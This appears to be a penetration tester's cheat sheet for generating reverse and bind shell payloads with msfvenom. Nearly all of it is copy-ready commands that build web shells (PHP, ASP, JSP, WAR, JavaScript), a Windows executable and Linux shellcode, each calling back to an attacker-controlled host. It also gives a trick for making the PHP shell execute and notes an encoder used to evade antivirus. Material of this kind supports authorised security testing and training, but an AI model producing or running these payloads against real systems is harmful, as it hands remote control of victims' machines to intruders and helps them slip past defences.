## Create reverse shell payload
* Common webshell in Kali: /usr/share/webshells
* Ref: https://www.offensive-security.com/metasploit-unleashed/msfvenom/
* msfvenom -a x86 --platform Windows ...
* **List payload: msfvenom -l payloads**
* -i 10: 10 iterations
* -s maximum_bytes.
* -v shell_code_variable
* **-f raw => full functional code**
* **-f python/c => payload only** 

Refs:
* https://medium.com/@PenTest_duck/offensive-msfvenom-from-generating-shellcode-to-creating-trojans-4be10179bb86

Web:
* **PHP: `msfvenom -p php/reverse_php LHOST=Attacker_IP LPORT=Attacker_Listener_Port -f raw > shell.php`**
* (Not allowed) PHP 2: `msfvenom -p php/meterpreter_reverse_tcp LHOST=Attacker_IP LPORT=Attacker_Listener_Port  -f raw > shell.php`
> * Then we need to add the <?php at the first line of the file so that it will execute as a PHP webpage:
> * `cat shell.php | pbcopy && echo '<?php ' | tr -d 'n' > shell.php && pbpaste >> shell.php`

* **ASP 1: (Unstaged - Can use netcat)  msfvenom -p windows/shell_reverse_tcp LHOST=Attacker_IP  LPORT=4444 -f asp > shell.asp**
* ASP 2: (Staged - Need Metasploit multi handler)  msfvenom -p windows/shell/reverse_tcp LHOST=Attacker_IP  LPORT=4444 -f asp > shell.asp
* (Not allowed) ASP: `msfvenom -p windows/meterpreter/reverse_tcp LHOST=Attacker_IP  LPORT=Attacker_Listener_Port  -f asp > shell.asp`
* JSP: `msfvenom -p java/jsp_shell_reverse_tcp LHOST=Attacker_IP LPORT=Attacker_Listener_Port  -f raw > shell.jsp`
* WAR: `msfvenom -p java/jsp_shell_reverse_tcp LHOST=Attacker_IP LPORT=Attacker_Listener_Port  -f war > shell.war`
* **Unicode JS: `msfvenom -p windows/shell_reverse_tcp LHOST=Attacker_IP LPORT=Attacker_Listener_Port -f js_le -e generic/none`**

Windows binary:
* Windows x86: **`msfvenom -p windows/shell_reverse_tcp LHOST=Attacker_IP LPORT=Attacker_Listener_Port EXITFUNC=thread -f exe -a x86 --platform windows -o revShell-winx86_pXXXX.exe`**

Linux C:
* x86 bind tcp: msfvenom -p linux/x86/shell_bind_tcp LPORT=4444 -f c -b "\x00\x0a\x0d\x20" –e x86/shikata_ga_nai
* x86 reverse tcp: msfvenom -p linux/x86/shell_reverse_tcp LPORT=4444 -f c –b "\x00\x0a\x0d\x20" –e x86/shikata_ga_nai
* x64 reverse tcp: msfvenom -p linux/x64/shell_reverse_tcp LPORT=4444 -f c –b "\x00\x0a\x0d\x20" –e x64/shikata_ga_nai

## Other MSFVenom options?
There’s plenty of other options to sink your teeth into, but they’re out of the scope for this article — Here’s a little list of the most common you’ll probably use that haven’t been covered already:
* -e will allow you to choose an encoder, the most common of which is x86\shikata_ga_nai. This is great for avoiding bad characters and evading AV… Although, the latter isn’t so true anymore.
* -b allows you to set bad characters. The bad characters for a specific exploit are often disclosed in the public exploit code itself.
* — list (that’s two dashes) will list payloads and formats, for example, if you want to see a list of all the possible payloads, run msfvenom --list payloads